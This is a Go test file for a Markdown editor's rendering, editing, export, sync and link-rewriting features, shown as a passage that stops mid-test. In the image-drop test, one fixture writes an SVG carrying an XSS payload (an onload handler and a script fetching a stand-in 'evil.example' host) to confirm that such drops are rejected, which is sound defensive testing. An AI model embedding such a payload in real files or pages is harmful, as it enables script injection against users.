package main

import (
	"bytes"
	"context"
	"image/color"
	"math"
	"os"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/vivaui/viva/app"
	"github.com/vivaui/viva/gfx"
	"github.com/vivaui/viva/ui"

	"markstack/internal/aiclient"
	"markstack/internal/exportdocx"
	"markstack/internal/exporthtml"
	"markstack/internal/exportpdf"
	"markstack/internal/exportpng"
	"markstack/internal/syncbackup"
	"markstack/internal/workspace"
)

func TestR2P0_1_CJKPlainParagraphEditingTrailingSpacesShiftEnterAndFindAlignment(t *testing.T) {
	state, driver := testDriver(t)
	state.preferences.CJKVisualSpacing = true
	if err := driver.Resize(1000, 780); err != nil {
		t.Fatal(err)
	}
	state.session.Current().Replace("中文English\n")
	clickID(t, driver, renderedModeID)
	clickID(t, driver, renderedRows.At(0))
	if err := driver.Key(gfx.KeyEnd, 0); err != nil {
		t.Fatal(err)
	}
	if state.rich.activeMixedSpan(&state.parsed, &state.preview) || (len(state.preview.blocks) > 0 && state.preview.blocks[0].technicalEditable) {
		t.Fatal("ordinary CJK+Latin plain paragraph must not activate mixed/technical editing span")
	}
	caretAtEnd, ok := state.rich.CaretBounds()
	if !ok {
		t.Fatal("missing CaretBounds at end of 中文English")
	}

	// (a) Trailing spaces must advance caret X past 'h', even after full syncRendered/Parse.
	if err := driver.Type("   "); err != nil {
		t.Fatal(err)
	}
	state.syncRendered(state.session.Current())
	if err := driver.Resize(1000, 780); err != nil {
		t.Fatal(err)
	}
	caretAfterSpaces, ok := state.rich.CaretBounds()
	if !ok || caretAfterSpaces.X <= caretAtEnd.X+1.0 {
		t.Fatalf("trailing spaces froze caret: before=%.2f after=%.2f", caretAtEnd.X, caretAfterSpaces.X)
	}

	// (a2) Soft-wrap right-edge spaces must move caret cleanly without freezing on row 0.
	stateWrap, driverWrap := testDriver(t)
	stateWrap.preferences.CJKVisualSpacing = true
	stateWrap.session.Current().Replace("中文" + strings.Repeat("a", 82) + "\n")
	if err := driverWrap.Resize(1000, 780); err != nil {
		t.Fatal(err)
	}
	clickID(t, driverWrap, renderedModeID)
	clickID(t, driverWrap, renderedRows.At(0))
	if err := driverWrap.Key(gfx.KeyEnd, 0); err != nil {
		t.Fatal(err)
	}
	beforeWrapCaret, ok := stateWrap.rich.CaretBounds()
	if !ok {
		t.Fatal("missing beforeWrapCaret")
	}
	if err := driverWrap.Type("  b"); err != nil {
		t.Fatal(err)
	}
	afterWrapCaret, ok := stateWrap.rich.CaretBounds()
	if !ok || (afterWrapCaret.Y == beforeWrapCaret.Y && afterWrapCaret.X <= beforeWrapCaret.X) {
		t.Fatalf("soft-wrap spaces froze caret: before=%+v after=%+v", beforeWrapCaret, afterWrapCaret)
	}

	// (b) Shift+Enter trailing '\n' in rich.input ("中文English\n") must move caret Y down to row 1.
	stateB2, driverB2 := testDriver(t)
	stateB2.preferences.CJKVisualSpacing = true
	stateB2.session.Current().Replace("中文English\n")
	if err := driverB2.Resize(1000, 780); err != nil {
		t.Fatal(err)
	}
	clickID(t, driverB2, renderedModeID)
	clickID(t, driverB2, renderedRows.At(0))
	if err := driverB2.Key(gfx.KeyEnd, 0); err != nil {
		t.Fatal(err)
	}
	row0Caret, ok := stateB2.rich.CaretBounds()
	if !ok {
		t.Fatal("missing row0Caret")
	}
	if _, err := stateB2.onRenderedTextEvent(app.TextEvent{Kind: app.TextCommandEvent, Command: app.TextInsertLineBreak}); err != nil {
		t.Fatal(err)
	}
	// Recompute rich wrap rows for "中文English\n" (matching rich_editor_layout.go:418) and verify caret moved to row 1!
	stateB2.rich.wrapCache.rows = stateB2.rich.wrapCanvas.WrapRows(stateB2.rich.wrapCache.rows[:0], stateB2.rich.input.String(), stateB2.rich.wrapSize, stateB2.rich.wrapCache.weight, stateB2.rich.rect.Width)
	trailingNLCaret, ok := stateB2.rich.CaretBounds()
	if !ok || trailingNLCaret.Y <= row0Caret.Y+5.0 {
		t.Fatalf("Shift+Enter trailing newline left caret stuck on row 0: row0Y=%.2f afterY=%.2f", row0Caret.Y, trailingNLCaret.Y)
	}

	// (c) IME Pinyin preedit on CJK+Latin paragraph must not jitter prefix X (-9.60px/+9.60px).
	stateI, driverI := testDriver(t)
	stateI.preferences.CJKVisualSpacing = true
	stateI.session.Current().Replace("中文English中文Test中文Demo\n")
	if err := driverI.Resize(1000, 780); err != nil {
		t.Fatal(err)
	}
	clickID(t, driverI, renderedModeID)
	clickID(t, driverI, renderedRows.At(0))
	if err := driverI.Key(gfx.KeyEnd, 0); err != nil {
		t.Fatal(err)
	}
	beforeIME, ok := stateI.rich.CaretBounds()
	if !ok {
		t.Fatal("missing beforeIME caret")
	}
	prefixOffset := len("中文English中文Test中文Demo")
	if err := driverI.Compose("ni"); err != nil {
		t.Fatal(err)
	}
	if err := driverI.Resize(1000, 780); err != nil {
		t.Fatal(err)
	}
	duringIME, ok := stateI.rich.caretBoundsAt(prefixOffset, false)
	if !ok || math.Abs(float64(duringIME.X-beforeIME.X)) > 0.1 {
		t.Fatalf("IME Pinyin preedit jittered prefix X: before=%.2f during=%.2f", beforeIME.X, duringIME.X)
	}
	_, _ = stateI.onRenderedTextEvent(app.TextEvent{Kind: app.TextCancelComposition})

	// (d) Cmd+F highlight on non-edited CJKVisualSpacing paragraph must align with rendered "Target" run.
	state2, driver2 := testDriver(t)
	state2.preferences.CJKVisualSpacing = true
	state2.session.Current().Replace("中文Alpha中文Beta中文Target\n")
	if err := driver2.Resize(1100, 780); err != nil {
		t.Fatal(err)
	}
	clickID(t, driver2, renderedModeID)
	clickID(t, driver2, findDocumentID)
	if err := driver2.Type("Target"); err != nil {
		t.Fatal(err)
	}
	if len(state2.find.visual) != 1 {
		t.Fatalf("expected 1 visual match for Target, got %+v", state2.find.visual)
	}
	blk := &state2.preview.blocks[0]
	if len(blk.technical) == 0 {
		t.Fatal("expected non-edited CJKVisualSpacing block to use technical runs")
	}
	var targetRunX float32 = -1
	for _, run := range blk.technical {
		if strings.Contains(run.text, "Target") {
			targetRunX = run.bounds.X
			break
		}
	}
	if targetRunX < 0 {
		t.Fatalf("could not locate Target in technical runs: %+v", blk.technical)
	}
	if engine := app.PlatformTextEngine(); engine != nil {
		var probe gfx.Canvas
		probe.SetTextEngine(engine)
		hlColor := ui.RGB(20, 100, 180)
		hlColor.Alpha = 0.36
		state2.preview.PaintFindMatch(&probe, state2.find.visual[0], 0, 0, hlColor)
		foundHL := false
		for _, r := range probe.Rectangles() {
			if r.Color == hlColor {
				foundHL = true
				if math.Abs(float64(r.Bounds.X-(targetRunX+blk.centerX))) > 1.0 {
					t.Fatalf("Cmd+F highlight X=%.2f misaligned from Target run X=%.2f", r.Bounds.X, targetRunX+blk.centerX)
				}
			}
		}
		if !foundHL {
			t.Fatal("PaintFindMatch painted zero highlight rectangles for Target")
		}
	}
}

func TestR2P0_2_RetractWebPSVGDropAndUnlock5K8192ImageEndToEnd(t *testing.T) {
	dir := canonicalTestDir(t)
	mdPath := filepath.Join(dir, "doc.md")
	if err := os.WriteFile(mdPath, []byte("# Gallery\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	svgPath := filepath.Join(dir, "xss.svg")
	if err := os.WriteFile(svgPath, []byte(`<svg onload="alert(1)"><script>fetch("https://evil.example")</script></svg>`), 0o600); err != nil {
		t.Fatal(err)
	}
	webpPath := filepath.Join(dir, "pic.webp")
	if err := os.WriteFile(webpPath, []byte("RIFF\x16\x00\x00\x00WEBPVP8X\x0a\x00\x00\x00\x00\x00\x00\x00\x0f\x00\x00\x0f\x00\x00"), 0o600); err != nil {
		t.Fatal(err)
	}
	png5KBytes := makeTestPNGBytes(t, 5120, 10, color.RGBA{R: 30, G: 160, B: 90, A: 255})
	png5KPath := filepath.Join(dir, "screen5k.png")
	if err := os.WriteFile(png5KPath, png5KBytes, 0o600); err != nil {
		t.Fatal(err)
	}

	state, driver := testDriver(t)
	m5OpenWorkspace(t, driver, dir)
	if !state.openFile(mdPath) {
		t.Fatal(state.message)
	}
	if err := driver.Resize(1200, 780); err != nil {
		t.Fatal(err)
	}
	clickID(t, driver, editModeID)

	// Dropping .svg or .webp must fail cleanly without creating assets/ or mutating doc.
	if err := state.insertDroppedMarkdownImages([]string{svgPath}, 100, 100); err == nil {
		t.Fatal("expected .svg drop to be rejected")
	}
	if err := state.insertDroppedMarkdownImages([]string{webpPath}, 100, 100); err == nil {
		t.Fatal("expected .webp drop to be rejected")
	}
	if _, err := os.Stat(filepath.Join(dir, "assets")); !os.IsNotExist(err) {
		t.Fatalf("rejected drops should not create assets dir: %v", err)
	}

	// Dropping 5120x10 5K PNG succeeds and renders across Canvas, decodeRichImage, and all 5 exporters.
	if err := state.insertDroppedMarkdownImages([]string{png5KPath}, 100, 100); err != nil {
		t.Fatalf("5120x10 5K PNG drop failed: %v", err)
	}
	clickID(t, driver, renderedModeID)
	cur := state.session.Current()
	docBytes := []byte(cur.Text())
	previewMap := state.markdownPreviewImagesForSource(cur, cur.Text())
	if len(previewMap) != 1 {
		t.Fatalf("expected 5120x10 PNG decoded in Canvas preview map, got %d", len(previewMap))
	}
	for _, img := range previewMap {
		if img.bitmap.Width != 5120 || img.bitmap.Height != 10 {
			t.Fatalf("unexpected Canvas preview bitmap dims %dx%d", img.bitmap.Width, img.bitmap.Height)
		}
	}
	loader := func(rel string) ([]byte, error) {
		return workspace.ReadAsset(state.session.Root, cur.Path, cur.SavedLocation(), rel)
	}
	htmlOut, err := exporthtml.RenderMarkdown(docBytes, loader)
	if err != nil || !bytes.Contains(htmlOut, []byte("data:image/png;base64,")) || bytes.Contains(htmlOut, []byte("[图片不可用")) {
		t.Fatalf("HTML export failed on 5120x10 PNG: err=%v", err)
	}
	clipHTML, _, err := exporthtml.RenderClipboardHTML(docBytes, loader)
	if err != nil || !strings.Contains(clipHTML, "data:image/png;base64,") {
		t.Fatalf("Rich clipboard HTML failed on 5120x10 PNG: err=%v", err)
	}
	font, err := exportpdf.BundledFont()
	if err != nil {
		t.Fatal(err)
	}
	pdfOut, err := exportpdf.RenderMarkdown(docBytes, loader, font)
	if err != nil || !bytes.Contains(pdfOut, []byte("/Subtype /Image")) {
		t.Fatalf("PDF export failed on 5120x10 PNG: err=%v", err)
	}
	docxOut, err := exportdocx.RenderMarkdown(docBytes, loader)
	if err != nil || len(docxOut) == 0 {
		t.Fatalf("DOCX export failed on 5120x10 PNG: err=%v", err)
	}
	pngOut, err := exportpng.RenderMarkdown(docBytes, loader)
	if err != nil || len(pngOut) == 0 {
		t.Fatalf("PNG export failed on 5120x10 PNG: err=%v", err)
	}
}

func TestR2P0_3_ChangesetPreservesCRLFAndBOMOnOpenAndClosedFiles(t *testing.T) {
	dir := canonicalTestDir(t)
	openCRLF := filepath.Join(dir, "open_win.md")
	closedCRLF := filepath.Join(dir, "closed_win.md")
	origContent := "\xef\xbb\xbf# Title\r\n\r\nOld line.\r\n"
	if err := os.WriteFile(openCRLF, []byte(origContent), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(closedCRLF, []byte(origContent), 0o600); err != nil {
		t.Fatal(err)
	}

	state, driver := testDriver(t)
	m5OpenWorkspace(t, driver, dir)
	if !state.openFile(openCRLF) {
		t.Fatal(state.message)
	}

	// MCP/AI changesets supply LF-delimited ProposedText.
	err := state.applySingleChangesetFile(changesetFileItem{
		RelSlash:     "open_win.md",
		AbsPath:      openCRLF,
		OriginalText: "# Title\r\n\r\nOld line.\r\n",
		ProposedText: "# Title\n\nUpdated open.\n",
	})
	if err != nil {
		t.Fatalf("applySingleChangesetFile on open CRLF tab failed: %v", err)
	}
	gotOpen, err := os.ReadFile(openCRLF)
	if err != nil || string(gotOpen) != "\xef\xbb\xbf# Title\r\n\r\nUpdated open.\r\n" {
		t.Fatalf("open CRLF+BOM corrupted: %q (err=%v)", string(gotOpen), err)
	}

	err = state.applySingleChangesetFile(changesetFileItem{
		RelSlash:     "closed_win.md",
		AbsPath:      closedCRLF,
		OriginalText: "# Title\r\n\r\nOld line.\r\n",
		ProposedText: "# Title\n\nUpdated closed.\n",
	})
	if err != nil {
		t.Fatalf("applySingleChangesetFile on closed CRLF file failed: %v", err)
	}
	gotClosed, err := os.ReadFile(closedCRLF)
	if err != nil || string(gotClosed) != "\xef\xbb\xbf# Title\r\n\r\nUpdated closed.\r\n" {
		t.Fatalf("closed CRLF+BOM corrupted: %q (err=%v)", string(gotClosed), err)
	}
}

func TestR2P0_6_SyncConflictAcceptRemoteProtectsOtherDirtyTabsAndNilBaseline(t *testing.T) {
	dir := canonicalTestDir(t)
	aPath := filepath.Join(dir, "a.md")
	bPath := filepath.Join(dir, "b.md")
	cfAPath := filepath.Join(dir, "a.conflict-Mac-20261208.md")
	cfBPath := filepath.Join(dir, "b.conflict-Mac-20261208.md")

	if err := os.WriteFile(aPath, []byte("\xef\xbb\xbfLocal A\r\nline2\r\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(bPath, []byte("Saved B on disk\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(cfAPath, []byte("Remote A\nline2\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(cfBPath, []byte("Remote B\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	state, driver := testDriver(t)
	m5OpenWorkspace(t, driver, dir)
	if !state.openFile(aPath) {
		t.Fatal(state.message)
	}
	tabAIdx := state.session.Active
	if !state.openFile(bPath) {
		t.Fatal(state.message)
	}
	tabBIdx := state.session.Active
	// Clean a.md is open in non-active tabAIdx; dirty b.md is open in active tabBIdx; Baseline is nil!
	if tabAIdx == tabBIdx || state.session.Active != tabBIdx {
		t.Fatalf("unexpected tab setup: tabA=%d tabB=%d active=%d", tabAIdx, tabBIdx, state.session.Active)
	}
	state.session.Tabs[tabBIdx].Replace("UNSAVED DRAFT IN B\n")
	if !state.session.Tabs[tabBIdx].Dirty() {
		t.Fatal("expected active b.md tab to be dirty")
	}
	state.sync.syncStateData.Baseline = nil
	state.sync.conflicts = []syncbackup.ConflictRecord{
		{
			ArchivePath:  "workspace/a.md",
			WorkspaceRel: "a.md",
			ConflictRel:  "a.conflict-Mac-20261208.md",
			LocalBytes:   []byte("Local A\r\nline2\r\n"),
			RemoteBytes:  []byte("Remote A\nline2\n"),
		},
		{
			ArchivePath:  "workspace/b.md",
			WorkspaceRel: "b.md",
			ConflictRel:  "b.conflict-Mac-20261208.md",
			LocalBytes:   []byte("Saved B on disk\n"),
			RemoteBytes:  []byte("Remote B\n"),
		},
	}

	// 1. Accept-remote on clean a.md tab while active b.md tab is dirty and Baseline == nil.
	(syncCoordinator{state: state}).resolveConflict(0, "accept-remote")

	if state.session.Tabs[tabAIdx].Dirty() {
		t.Fatal("a.md tab was left dirty/conflicted after accept-remote")
	}
	diskA, err := os.ReadFile(aPath)
	if err != nil || string(diskA) != "Remote A\nline2\n" {
		t.Fatalf("a.md disk bytes = %q, err=%v", string(diskA), err)
	}
	if tab := state.session.Tabs[tabAIdx]; tab.HasBOM() || tab.Newline() != "\n" || tab.Text() != string(diskA) {
		t.Fatalf("a.md tab did not adopt remote BOM/newlines: BOM=%v newline=%q text=%q", tab.HasBOM(), tab.Newline(), tab.Text())
	}
	// b.md unsaved draft MUST NOT have been flushed to disk!
	diskB, err := os.ReadFile(bPath)
	if err != nil || string(diskB) != "Saved B on disk\n" {
		t.Fatalf("active dirty b.md tab was wrongly flushed to disk: %q", string(diskB))
	}
	if !state.session.Tabs[tabBIdx].Dirty() || state.session.Tabs[tabBIdx].Text() != "UNSAVED DRAFT IN B\n" {
		t.Fatalf("b.md in-memory draft lost: dirty=%v text=%q", state.session.Tabs[tabBIdx].Dirty(), state.session.Tabs[tabBIdx].Text())
	}
	if state.sync.syncStateData.Baseline == nil || state.sync.syncStateData.Baseline["workspace/a.md"] == "" {
		t.Fatalf("Baseline not initialized/updated: %+v", state.sync.syncStateData.Baseline)
	}
	if _, err := os.Stat(cfAPath); !os.IsNotExist(err) {
		t.Fatalf("expected conflict copy %s removed, err=%v", cfAPath, err)
	}

	// 2. Accept-remote on dirty b.md must refuse cleanly without clobbering unsaved edits or deleting conflict copy.
	(syncCoordinator{state: state}).resolveConflict(0, "accept-remote")
	if len(state.sync.conflicts) != 1 || state.session.Tabs[tabBIdx].Text() != "UNSAVED DRAFT IN B\n" {
		t.Fatalf("expected dirty tab accept-remote to refuse cleanly: conflicts=%d text=%q", len(state.sync.conflicts), state.session.Tabs[tabBIdx].Text())
	}
	if _, err := os.Stat(cfBPath); err != nil {
		t.Fatalf("refused conflict must keep conflict copy on disk: %v", err)
	}
}

func TestR2P1_2_SmartPunctTableLinksReplacementCanvasUndoAndIMECommitCRLF(t *testing.T) {
	// 1. Source mode: GFM table separator, link URL/title, HasReplacement, and IME multi-line CRLF commit.
	dir := t.TempDir()
	winPath := filepath.Join(dir, "win.md")
	if err := os.WriteFile(winPath, []byte(""), 0o600); err != nil {
		t.Fatal(err)
	}
	state, driver := testDriver(t)
	state.preferences.SmartPunctuation = true
	state.preferences.Language = "en"
	if !state.openFile(winPath) {
		t.Fatal(state.message)
	}
	if err := driver.Resize(1100, 780); err != nil {
		t.Fatal(err)
	}
	clickID(t, driver, editModeID)
	tableAndLink := "| Name | Age |\n| --- | :---: |\n[docs](https://example.com/my--page \"Docs\")\n"
	for _, r := range tableAndLink {
		if r == '\n' {
			if err := driver.Key(gfx.KeyEnter, 0); err != nil {
				t.Fatal(err)
			}
			continue
		}
		if err := driver.Type(string(r)); err != nil {
			t.Fatal(err)
		}
	}
	if got := state.session.Current().Text(); got != tableAndLink {
		t.Fatalf("Source SmartPunct corrupted table/link:\ngot:  %q\nwant: %q", got, tableAndLink)
	}

	// Source HasReplacement guard: must replace target range instead of dropping Replacement.
	state.session.Current().Replace("hello x")
	state.session.Current().Editor.MoveTo(7, false)
	_, _ = state.onMarkdownSourceTextEvent(app.TextEvent{
		Kind:           app.TextInsert,
		Text:           `"`,
		HasReplacement: true,
		Replacement:    app.TextRange{Start: 6, End: 7},
	})
	if got := state.session.Current().Text(); got != `hello "` {
		t.Fatalf("Source HasReplacement dropped replacement: got %q, want %q", got, `hello "`)
	}

	// Source IME composition commit with multi-line text into CRLF doc must normalize newlines.
	crlfPath := filepath.Join(dir, "crlf.md")
	if err := os.WriteFile(crlfPath, []byte("head\r\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if !state.openFile(crlfPath) {
		t.Fatal(state.message)
	}
	doc := state.session.Current()
	doc.Editor.MoveTo(doc.Editor.RuneCount(), false)
	_, _ = state.onMarkdownSourceTextEvent(app.TextEvent{Kind: app.TextSetMarked, Text: "ni", Selection: app.TextRange{Start: 2, End: 2}})
	if !doc.Composing() {
		t.Fatal("expected active IME composition")
	}
	_, _ = state.onMarkdownSourceTextEvent(app.TextEvent{Kind: app.TextInsert, Text: "第一行\n第二行"})
	if got := doc.Text(); got != "head\r\n第一行\r\n第二行" {
		t.Fatalf("IME commit skipped CRLF normalization: %q", got)
	}

	// 2. Canvas mode: GFM table separator, link URL/title, and collapsed caret on SmartPunct Undo.
	stateC, driverC := testDriver(t)
	stateC.preferences.SmartPunctuation = true
	stateC.preferences.Language = "zh"
	stateC.session.Current().Replace("你好\n")
	if err := driverC.Resize(1100, 780); err != nil {
		t.Fatal(err)
	}
	clickID(t, driverC, renderedModeID)
	clickID(t, driverC, renderedRows.At(0))
	if err := driverC.Key(gfx.KeyEnd, 0); err != nil {
		t.Fatal(err)
	}
	for range 3 {
		if err := driverC.Type("."); err != nil {
			t.Fatal(err)
		}
	}
	stateC.syncRendered(stateC.session.Current())
	if !strings.HasPrefix(stateC.session.Current().Text(), "你好……") {
		t.Fatalf("expected CJK ellipsis 你好……, got %q", stateC.session.Current().Text())
	}
	if _, err := driverC.ShortcutChord(primaryModifier(), 'z'); err != nil {
		t.Fatal(err)
	}
	if stateC.rich.input == nil {
		t.Fatal("expected active rich.input after Undo")
	}
	sel := stateC.rich.input.Selection()
	if sel.Start != sel.End || sel.Start != 4 {
		t.Fatalf("Canvas Undo after '...' -> '……' left non-collapsed selection %+v, want {4,4}", sel)
	}

	// Also verify Canvas mode preserves GFM table separator and Markdown link URL/title when typed keystroke-by-keystroke.
	for _, tc := range []struct {
		initial string
		typed   string
		wantSub string
	}{
		{"row\n", "| --- | --- |", "| --- | --- |"},
		{"See \n", `[docs](guide/my--page.md "Docs")`, `guide/my--page.md "Docs"`},
	} {
		st, dr := testDriver(t)
		st.preferences.SmartPunctuation = true
		st.preferences.Language = "en"
		st.chrome.locale.SetSystemEnglish(true)
		st.session.Current().Replace(tc.initial)
		if err := dr.Resize(1100, 780); err != nil {
			t.Fatal(err)
		}
		clickID(t, dr, renderedModeID)
		clickID(t, dr, renderedRows.At(0))
		if tc.initial == "row\n" {
			if err := dr.SelectText(0, 3); err != nil {
				t.Fatal(err)
			}
		} else {
			if err := dr.Key(gfx.KeyEnd, 0); err != nil {
				t.Fatal(err)
			}
		}
		for _, r := range tc.typed {
			if err := dr.Type(string(r)); err != nil {
				t.Fatal(err)
			}
		}
		if st.rich.active {
			st.syncRendered(st.session.Current())
		}
		if !strings.Contains(st.session.Current().Text(), tc.wantSub) {
			t.Fatalf("Canvas SmartPunct corrupted %q -> got %q, want substring %q", tc.typed, st.session.Current().Text(), tc.wantSub)
		}
	}
}

func TestR2P1_4_EscapeMarkdownRelPathSpecialDelimitersAndLiteralCJK(t *testing.T) {
	cases := []struct {
		in, want string
	}{
		{"C#指南.md", "C%23指南.md"},
		{"第一章 绪论.md", "第一章%20绪论.md"},
		{"faq?.md", "faq%3F.md"},
		{"section(1).md", "section%281%29.md"},
		{"100%完成.md", "100%25完成.md"},
		{"../子目录/C# 进阶(2)?.md", "../子目录/C%23%20进阶%282%29%3F.md"},
	}
	for _, tc := range cases {
		if got := workspace.EscapeMarkdownRelPath(tc.in); got != tc.want {
			t.Fatalf("escapeMarkdownRelPath(%q) = %q, want %q", tc.in, got, tc.want)
		}
	}

	// End-to-end rename rewrite must produce links that localMarkdownLinks + markdownLinkURL resolve back!
	for _, newBaseName := range []string{"C#指南.md", "faq?.md", "section1).md", "100%完成.md", "第一章 绪论.md"} {
		if runtime.GOOS == "windows" && strings.ContainsAny(newBaseName, "<>:\"/\\|?*") {
			continue
		}
		dir := canonicalTestDir(t)
		refPath := filepath.Join(dir, "index.md")
		oldTarget := filepath.Join(dir, "a.md")
		newTarget := filepath.Join(dir, newBaseName)
		if err := os.WriteFile(refPath, []byte("Read [guide](a.md).\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(oldTarget, []byte("# Guide\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		state, driver := testDriver(t)
		m5OpenWorkspace(t, driver, dir)
		if err := os.Rename(oldTarget, newTarget); err != nil {
			t.Fatal(err)
		}
		state.rewriteWorkspaceMarkdownLinks(oldTarget, newTarget)

		rewrittenBytes, err := os.ReadFile(refPath)
		if err != nil {
			t.Fatal(err)
		}
		rewritten := string(rewrittenBytes)
		if strings.Contains(newBaseName, "第一章") && !strings.Contains(rewritten, "第一章%20绪论.md") {
			t.Fatalf("CJK characters were mangled by percent-encoding: %q", rewritten)
		}
		var links workspace.LinkIndex
		links.Update(rewritten)
		if len(links.Links) != 1 {
			t.Fatalf("rename to %q produced unparseable Markdown link %q (parsed=%d)", newBaseName, rewritten, len(links.Links))
		}
		parsedURL, local := workspace.MarkdownLinkURL(links.Links[0].Destination)
		if !local || filepath.Clean(filepath.Join(dir, filepath.FromSlash(parsedURL.Path))) != newTarget {
			t.Fatalf("rename to %q produced destination %q resolving to %q, want %q", newBaseName, links.Links[0].Destination, parsedURL.Path, newTarget)
		}
	}
}

func TestR2P1_13a_AIGhostTextWordByWordAcceptanceSurvivesCanvasPaintFrame(t *testing.T) {
	state, driver := testDriver(t)
	state.preferences.Labs.GhostText = true
	state.ai.config = aiclient.Config{Provider: "ollama", BaseURL: "http://127.0.0.1:11434", Model: "test-model"}
	state.session.Current().Replace("Hello \n")
	if err := driver.Resize(1100, 780); err != nil {
		t.Fatal(err)
	}
	clickID(t, driver, renderedModeID)
	clickID(t, driver, renderedRows.At(0))
	if err := driver.Key(gfx.KeyEnd, 0); err != nil {
		t.Fatal(err)
	}
	cur := state.session.Current()
	state.syncDocumentGenerations()
	cb, ok := state.aiCtrl().currentGhostCaretByte()
	if !ok {
		t.Fatal("expected valid ghost caret byte at end of paragraph")
	}
	state.ai.ghost.docID = cur.ID
	state.ai.ghost.generation = state.documentGeneration(cur)
	state.ai.ghost.caretByte = cb
	state.ai.ghost.source = cur.Editor.CommittedString()
	state.ai.ghost.suggestion = "world and universe"
	state.ai.ghost.active = true

	if !state.aiCtrl().acceptAIGhost(true) {
		t.Fatal("acceptAIGhost(true) returned false")
	}
	// Simulate next paint frame (ui.go runs syncRendered + resize/paint).
	state.syncRendered(cur)
	if err := driver.Resize(1100, 780); err != nil {
		t.Fatal(err)
	}
	if !state.aiCtrl().ghostSuggestionValid() || state.ai.ghost.suggestion != " and universe" {
		t.Fatalf("ghost remainder lost after paint frame: valid=%v suggestion=%q", state.aiCtrl().ghostSuggestionValid(), state.ai.ghost.suggestion)
	}
	if !state.aiCtrl().acceptAIGhost(false) {
		t.Fatal("acceptAIGhost(false) on remainder failed")
	}
	if got := cur.Text(); got != "Hello world and universe\n" {
		t.Fatalf("final accepted text = %q, want %q", got, "Hello world and universe\n")
	}
}

func TestR2P1_4_WikiLinkAndRenameFallbackBeforeVaultDaemonReady(t *testing.T) {
	t.Run("no_daemon_uses_session_nodes_without_spawning_daemon", func(t *testing.T) {
		dir := canonicalTestDir(t)
		indexPath := filepath.Join(dir, "index.md")
		guidePath := filepath.Join(dir, "guide.md")
		if err := os.WriteFile(indexPath, []byte("See [Guide](guide.md) and [[guide]].\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(guidePath, []byte("# Guide\n\n## Intro\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		nodes, err := workspace.Scan(dir)
		if err != nil {
			t.Fatal(err)
		}
		state := newModel()
		t.Cleanup(state.shutdownBackground)
		state.session.Root = dir
		state.session.Nodes = nodes

		state.updateWikiLinkMatches("guide")
		if len(state.wikiLink.matches) == 0 || state.wikiLink.matches[0].RelPath != "guide.md" || state.wikiLink.matches[0].CreateNew {
			t.Fatalf("updateWikiLinkMatches(guide) without daemon = %+v, want guide.md", state.wikiLink.matches)
		}
		if workspace.PeekVaultDaemon(dir) != nil {
			t.Fatal("updateWikiLinkMatches lazily spawned an unreferenced VaultDaemon")
		}

		renamedPath := filepath.Join(dir, "guide v2.md")
		if err := os.Rename(guidePath, renamedPath); err != nil {
			t.Fatal(err)
		}
		state.rewriteWorkspaceMarkdownLinks(guidePath, renamedPath)
		if workspace.PeekVaultDaemon(dir) != nil {
			t.Fatal("rewriteWorkspaceMarkdownLinks lazily spawned an unreferenced VaultDaemon")
		}
		got, err := os.ReadFile(indexPath)
		if err != nil {
			t.Fatal(err)
		}
		want := "See [Guide](guide%20v2.md) and [[guide v2]].\n"
		if string(got) != want {
			t.Fatalf("index.md = %q, want %q", string(got), want)
		}
	})

	t.Run("active_unready_daemon_falls_back_to_session_nodes", func(t *testing.T) {
		dir := canonicalTestDir(t)
		notesDir := filepath.Join(dir, "notes")
		if err := os.MkdirAll(notesDir, 0o755); err != nil {
			t.Fatal(err)
		}
		indexPath := filepath.Join(dir, "index.md")
		guidePath := filepath.Join(notesDir, "guide.md")
		if err := os.WriteFile(indexPath, []byte("Read [Guide](notes/guide.md#intro) and [[notes/guide]].\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(guidePath, []byte("# Guide\n\n## Intro\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		release, err := workspace.RegisterUnreadyVaultDaemonForTest(dir)
		if err != nil {
			t.Fatal(err)
		}
		t.Cleanup(release)

		state, driver := testDriver(t)
		t.Cleanup(state.shutdownBackground)
		m5OpenWorkspace(t, driver, dir)

		daemon := workspace.PeekVaultDaemon(dir)
		if daemon == nil {
			t.Fatal("expected active registered VaultDaemon")
		}
		if snap := daemon.Snapshot(); snap == nil || snap.Ready || len(snap.NoteRelatives()) != 0 {
			t.Fatalf("expected empty unready snapshot, got %+v", snap)
		}

		state.updateWikiLinkMatches("")
		if len(state.wikiLink.matches) != 2 {
			t.Fatalf("updateWikiLinkMatches(\"\") while unready = %+v, want 2 notes", state.wikiLink.matches)
		}
		state.updateWikiLinkMatches("guide")
		if len(state.wikiLink.matches) == 0 || state.wikiLink.matches[0].RelPath != "notes/guide.md" || state.wikiLink.matches[0].CreateNew {
			t.Fatalf("updateWikiLinkMatches(\"guide\") while unready = %+v, want notes/guide.md", state.wikiLink.matches)
		}
		state.updateWikiLinkMatches("guide#intro")
		if len(state.wikiLink.matches) != 1 || state.wikiLink.matches[0].Heading != "Intro" {
			t.Fatalf("updateWikiLinkMatches(\"guide#intro\") while unready = %+v, want Intro heading", state.wikiLink.matches)
		}

		renamedPath := filepath.Join(notesDir, "guide final.md")
		if err := os.Rename(guidePath, renamedPath); err != nil {
			t.Fatal(err)
		}
		state.rewriteWorkspaceMarkdownLinks(guidePath, renamedPath)
		got, err := os.ReadFile(indexPath)
		if err != nil {
			t.Fatal(err)
		}
		want := "Read [Guide](notes/guide%20final.md#intro) and [[notes/guide final]].\n"
		if string(got) != want {
			t.Fatalf("index.md while daemon unready = %q, want %q", string(got), want)
		}
	})

	t.Run("ready_daemon_merges_and_deduplicates_unindexed_session_nodes", func(t *testing.T) {
		dir := canonicalTestDir(t)
		bPath := filepath.Join(dir, "beta.md")
